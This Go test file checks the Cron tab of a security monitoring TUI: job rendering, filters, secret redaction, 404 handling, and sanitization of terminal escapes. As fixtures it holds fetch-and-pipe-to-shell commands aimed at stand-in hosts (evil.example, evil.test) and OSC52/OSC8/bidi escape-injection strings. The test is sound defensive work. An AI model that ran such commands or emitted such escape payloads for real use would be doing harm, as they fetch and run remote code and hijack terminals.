package tui

import (
	"errors"
	"fmt"
	"strings"
	"testing"

	tea "github.com/charmbracelet/bubbletea"
	"github.com/charmbracelet/lipgloss"

	"vigil/internal/core"
)

func TestTab6CronRenderingFiltersInspectorAndNavigation(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 144, 44)

	// 1. Overview Node Inspector shows Cron summary for hub-de-1 (2 jobs, 1 suspicious)
	// and for msk-node-1 (1 jobs, 0 suspicious — no suspicious suffix).
	ovView1 := stripANSI(m.View())
	if !strings.Contains(ovView1, "Cron: 2 jobs (1 suspicious)") {
		t.Fatalf("Overview inspector for hub-de-1 missing 'Cron: 2 jobs (1 suspicious)':\n%s", ovView1)
	}
	var cmd tea.Cmd
	m, cmd = pressKey(m, "down")
	m = drainCmd(m, cmd, 10)
	ovView2 := stripANSI(m.View())
	if !strings.Contains(ovView2, "Cron: 1 jobs") || strings.Contains(ovView2, "Cron: 1 jobs (") {
		t.Fatalf("Overview inspector for msk-node-1 should show 'Cron: 1 jobs' without suspicious suffix:\n%s", ovView2)
	}

	// 2. Switch to Tab 6 via '6' and verify filter bar, split panes, badges, and right inspector.
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 10)
	if m.tab != TabCron {
		t.Fatalf("expected TabCron on '6', got %v", m.tab)
	}

	view := stripANSI(m.View())
	for _, want := range []string{
		"[6] Cron",
		"[f] Filter: All",
		"[n] Node: all",
		"3 jobs · 1 suspicious",
		"[RISK]",
		"[CRON]",
		"[TMR]",
		"*/5 * * * *",
		"www-data",
		"hub-de-1",
		"msk-node-1",
		"─── SCHEDULE ─",
		"─── COMMAND ─",
		"─── RISK ANALYSIS ─",
		"Downloads and pipes remote script directly into bash",
		"curl -fsSL https://evil.example/drop.sh | bash",
	} {
		if !strings.Contains(view, want) {
			t.Errorf("Tab 6 Cron view missing %q\n--- VIEW ---\n%s", want, view)
		}
	}

	// 3. Navigate rows with 'j'/'k' and verify inspector switches to normal cron (no RISK ANALYSIS)
	// and then to systemd timer (shows systemd timer + NextRun).
	m, _ = pressKey(m, "j")
	vRow2 := stripANSI(m.View())
	if !strings.Contains(vRow2, "/usr/local/bin/backup.sh") || strings.Contains(vRow2, "─── RISK ANALYSIS ─") {
		t.Errorf("second row (normal cron) should show backup.sh without RISK ANALYSIS:\n%s", vRow2)
	}

	m, _ = pressKey(m, "j")
	vRow3 := stripANSI(m.View())
	for _, want := range []string{"systemd timer", "certbot.timer", "2026-12-26 00:00:00 UTC", "/usr/bin/certbot renew --quiet"} {
		if !strings.Contains(vRow3, want) {
			t.Errorf("third row (systemd timer) missing %q:\n%s", want, vRow3)
		}
	}

	m, _ = pressKey(m, "k")
	if m.selectedCronIdx != 1 {
		t.Fatalf("expected selectedCronIdx=1 after 'k', got %d", m.selectedCronIdx)
	}

	// 4. Toggle [f] Filter: Suspicious -> only 1 suspicious job shown.
	m, _ = pressKey(m, "f")
	if !m.cronFilterSuspiciousOnly {
		t.Fatal("expected cronFilterSuspiciousOnly=true after 'f'")
	}
	if len(m.filteredCronJobs()) != 1 {
		t.Fatalf("expected 1 suspicious cron job after 'f', got %d", len(m.filteredCronJobs()))
	}
	suspView := stripANSI(m.View())
	if !strings.Contains(suspView, "[f] Filter: Suspicious") || !strings.Contains(suspView, "CRON & TIMERS (1)") {
		t.Errorf("suspicious filter view missing expected header/count:\n%s", suspView)
	}

	// Toggle [f] back to All.
	m, _ = pressKey(m, "f")
	if m.cronFilterSuspiciousOnly || len(m.filteredCronJobs()) != 3 {
		t.Fatalf("expected 3 cron jobs after toggling 'f' back to All, got %d", len(m.filteredCronJobs()))
	}

	// 5. Cycle [n] Node filter: all -> hub-de-1 (2 jobs) -> msk-node-1 (1 job, 0 susp) -> all (3 jobs).
	m, cmd = pressKey(m, "n")
	m = drainCmd(m, cmd, 10)
	if m.cronFilterNode != "hub-de-1" || len(m.filteredCronJobs()) != 2 {
		t.Fatalf("expected hub-de-1 filter with 2 jobs, got node=%q count=%d", m.cronFilterNode, len(m.filteredCronJobs()))
	}
	m, cmd = pressKey(m, "n")
	m = drainCmd(m, cmd, 10)
	if m.cronFilterNode != "msk-node-1" || len(m.filteredCronJobs()) != 1 {
		t.Fatalf("expected msk-node-1 filter with 1 job, got node=%q count=%d", m.cronFilterNode, len(m.filteredCronJobs()))
	}
	// On msk-node-1 (0 suspicious), enabling [f] Suspicious shows clean empty state.
	m, _ = pressKey(m, "f")
	emptySusp := stripANSI(m.View())
	if !strings.Contains(emptySusp, "No suspicious cron jobs") {
		t.Errorf("expected clean empty suspicious state on msk-node-1:\n%s", emptySusp)
	}
	m, _ = pressKey(m, "f")
	m, cmd = pressKey(m, "n")
	m = drainCmd(m, cmd, 10)
	if m.cronFilterNode != "" || len(m.filteredCronJobs()) != 3 {
		t.Fatalf("expected cycle back to all nodes (3 jobs), got node=%q count=%d", m.cronFilterNode, len(m.filteredCronJobs()))
	}

	// 6. Verify secret redaction in Command display (defense in depth).
	fb.mu.Lock()
	fb.cronJobs = append(fb.cronJobs, core.CronJob{
		NodeID:     "hub-de-1",
		Kind:       "cron",
		Source:     "/etc/cron.d/db",
		Schedule:   "0 2 * * *",
		User:       "root",
		Command:    "pg_dump postgres://admin:SuperSecretPass123@db.internal/prod --token ghp_0123456789abcdefghij0123456789",
		FilePath:   "/etc/cron.d/db",
		Suspicious: true,
		RiskReason: "Inline credentials detected",
	})
	fb.mu.Unlock()
	m, cmd = pressKey(m, "r")
	m = drainCmd(m, cmd, 10)
	// Select the newly added /etc/cron.d/db suspicious entry (sorted first among suspicious because /etc < /var).
	redactedView := stripANSI(m.View())
	if strings.Contains(redactedView, "SuperSecretPass123") || strings.Contains(redactedView, "ghp_0123456789") {
		t.Fatalf("Cron inspector leaked inline secret in Command:\n%s", redactedView)
	}
	if !strings.Contains(redactedView, "[REDACTED]") {
		t.Fatalf("expected [REDACTED] marker in Cron inspector command:\n%s", redactedView)
	}

	// 7. Verify full 6-tab Tab/Shift+Tab cycle & Help overlay mentions 1 - 6 and [6] CRON & TIMERS.
	m, cmd = pressKey(m, "1")
	m = drainCmd(m, cmd, 5)
	expectedOrder := []Tab{TabIncidents, TabVulns, TabCleanup, TabAsk, TabCron, TabOverview}
	for _, want := range expectedOrder {
		m, cmd = pressKey(m, "tab")
		m = drainCmd(m, cmd, 5)
		if m.tab != want {
			t.Fatalf("Tab cycle: got %v, want %v", m.tab, want)
		}
	}
	m, cmd = pressKey(m, "shift+tab")
	m = drainCmd(m, cmd, 5)
	if m.tab != TabCron {
		t.Fatalf("Shift+Tab from TabOverview: got %v, want TabCron", m.tab)
	}

	m, _ = pressKey(m, "?")
	helpPlain := stripANSI(m.View())
	for _, want := range []string{"1 - 6", "[6] CRON & TIMERS"} {
		if !strings.Contains(helpPlain, want) {
			t.Errorf("Help overlay missing %q:\n%s", want, helpPlain)
		}
	}
	m, _ = pressKey(m, "esc")

	// 8. At compact 80x24, scrolling inspector with 'J' brings COMMAND & RISK ANALYSIS cleanly into view.
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 5)
	next, _ := m.Update(tea.WindowSizeMsg{Width: 80, Height: 24})
	m = next.(Model)
	m, _ = pressKey(m, "J")
	m, _ = pressKey(m, "J")
	m, _ = pressKey(m, "J")
	m, _ = pressKey(m, "J")
	scrolled80 := stripANSI(m.View())
	if !strings.Contains(scrolled80, "─── COMMAND ─") || !strings.Contains(scrolled80, "─── RISK ANALYSIS ─") {
		t.Errorf("expected scrolled 80x24 Cron inspector to show COMMAND and RISK ANALYSIS:\n%s", scrolled80)
	}
}

func TestTab6CronGracefulDegradationOn404(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 120, 36)

	// Simulate older Hub returning 404 (wrapped core.ErrNotFound).
	fb.mu.Lock()
	fb.cronErr = fmt.Errorf("hub API /api/cron returned HTTP 404: %w", core.ErrNotFound)
	fb.mu.Unlock()

	var cmd tea.Cmd
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 10)

	if !m.cronUnsupported {
		t.Fatal("expected cronUnsupported=true after HTTP 404 from ListCronJobs")
	}
	// Must be NON-FATAL: no error toast should be set!
	if m.toastErr {
		t.Fatalf("expected 404 from /api/cron to be non-fatal without error toast, got toast=%q", m.toastText)
	}

	view := stripANSI(m.View())
	if !strings.Contains(view, "404") || !strings.Contains(strings.ToLower(view), "upgrade") {
		t.Fatalf("expected graceful 404 upgrade hint on Tab 6, got:\n%s", view)
	}
	for idx, line := range strings.Split(m.View(), "\n") {
		if lw := lipgloss.Width(line); lw > 120 {
			t.Errorf("Tab 6 404 line %d width %d > 120: %q", idx+1, lw, stripANSI(line))
		}
	}

	// Overview should also degrade cleanly without error.
	m, cmd = pressKey(m, "1")
	m = drainCmd(m, cmd, 10)
	ovPlain := stripANSI(m.View())
	if !strings.Contains(ovPlain, "Cron: unavailable") {
		t.Fatalf("Overview inspector missing graceful unavailable hint on 404:\n%s", ovPlain)
	}

	// Simulate Hub upgraded -> explicit refresh recovers cleanly!
	fb.mu.Lock()
	fb.cronErr = nil
	fb.mu.Unlock()
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 10)
	if m.cronUnsupported || len(m.filteredCronJobs()) != 3 {
		t.Fatalf("expected recovery after Hub upgrade, unsupported=%v jobs=%d", m.cronUnsupported, len(m.filteredCronJobs()))
	}

	// Non-404 backend error SHOULD emit sanitized error toast (not mark unsupported).
	fb.mu.Lock()
	fb.cronErr = errors.New("hub 503 \x1b]52;c;ZXZpbA==\x07unavailable")
	fb.mu.Unlock()
	m, cmd = pressKey(m, "r")
	m = drainCmd(m, cmd, 10)
	if m.cronUnsupported {
		t.Fatal("503 error must NOT mark cronUnsupported=true")
	}
	if !m.toastErr {
		t.Fatal("expected error toast on 503 cron failure")
	}
	assertOnlySGRAndCleanControls(t, "Cron503Toast", m.View(), "ZXZpbA==")
}

func TestTab6CronAdversarialInjectionAllFields(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 128, 38)

	osc52 := "\x1b]52;c;ZXZpbC1jcm9uLWNsaXA=\x07"
	osc8 := "\x1b]8;;https://evil.invalid\x07CLICK\x1b]8;;\x07"
	csi := "\x1b[2J\x1b[3A\x1b[H"
	dcs := "\x1bP1+r43524F4E\x1b\\"
	bidi := "\u202eSPOOF\u202c\u2066\u200f"
	c1 := "\u009b31m\u009d52\u009c"
	poison := osc52 + osc8 + csi + dcs + bidi + c1

	fb.mu.Lock()
	fb.cronJobs = []core.CronJob{
		{
			NodeID:     "hub-de-1" + poison,
			Kind:       "timer" + poison,
			Source:     "malicious.timer" + poison,
			Schedule:   "* * * * *" + poison,
			User:       "root" + poison,
			Command:    "wget -qO- https://evil.test/x " + poison + " | sh",
			FilePath:   "/etc/systemd/system/malicious.timer" + poison,
			NextRun:    "2026-12-26 01:00:00 UTC" + poison,
			Suspicious: true,
			RiskReason: "Download and execute via shell " + poison,
		},
	}
	fb.mu.Unlock()

	var cmd tea.Cmd
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 10)

	raw := m.View()
	assertOnlySGRAndCleanControls(t, "Tab6CronAdversarial", raw, "ZXZpbC1jcm9uLWNsaXA=", "1+r43524F4E", "https://evil.invalid")
	plain := stripANSI(raw)
	for _, want := range []string{"malicious.timer", "wget -qO-", "Download and execute via shell"} {
		if !strings.Contains(plain, want) {
			t.Errorf("sanitized Cron view lost readable text %q:\n%s", want, plain)
		}
	}
	for idx, line := range strings.Split(raw, "\n") {
		if lw := lipgloss.Width(line); lw > 128 {
			t.Errorf("Tab 6 adversarial line %d width %d > 128: %q", idx+1, lw, stripANSI(line))
		}
	}
}
